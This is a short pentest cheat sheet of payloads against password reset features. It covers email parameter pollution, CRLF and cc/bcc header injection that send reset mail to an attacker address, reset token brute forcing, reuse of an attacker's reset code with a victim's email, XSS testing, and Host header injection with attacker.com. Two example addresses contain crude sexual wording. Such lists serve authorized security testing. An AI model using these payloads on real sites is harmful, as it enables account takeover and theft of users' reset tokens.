# Password reset

- For testing multiple email ID:
    - `email=victim@tld.xyz&email=victim=attacker@tld.xyz`
    - `email="victim@mail.tld%0a%0dcc:attacker@mail.tld"`
    - `{"email":["victim@mail.tld","atracker@mail.tld"]}`
    - [`user@email.com](mailto:user@email.com)[&bcc:attacker@email.com](mailto:&bcc:attacker@email.com)`
    - [`email=victimspussy@ymail.com](mailto:email=victimspussy@ymail.com)[:attackersdick@ymail.com](mailto::attackersdick@ymail.com)`

- Try to brute force the reset token
- Try to use `attackers` reset code with the `victims` email ID

- Test the password and username field for XSS payload
- Try to inject something like

```
HOST: attacker.com?.original.com
```

It might work because it might not have those checks properly.